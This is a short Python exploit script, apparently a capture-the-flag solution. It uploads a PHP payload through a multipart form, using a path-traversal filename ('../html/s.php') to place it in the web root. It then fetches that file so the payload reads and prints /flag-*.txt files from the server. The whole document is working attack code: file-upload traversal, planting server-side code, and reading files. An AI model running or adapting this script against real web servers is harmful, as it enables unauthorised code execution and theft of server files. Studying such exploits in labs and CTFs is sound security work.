import sys, urllib.request
base = sys.argv[1].rstrip('/')
b = '----x'
code = b"<?php foreach(glob('/flag-*.txt') as $f) echo file_get_contents($f);"
body = (f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="../html/s.php"\r\nContent-Type: application/octet-stream\r\n\r\n').encode() + code + f'\r\n--{b}--\r\n'.encode()
urllib.request.urlopen(urllib.request.Request(base + '/', data=body, headers={'Content-Type': f'multipart/form-data; boundary={b}'})).read()
print(urllib.request.urlopen(base + '/s.php').read().decode(), file=sys.stderr)
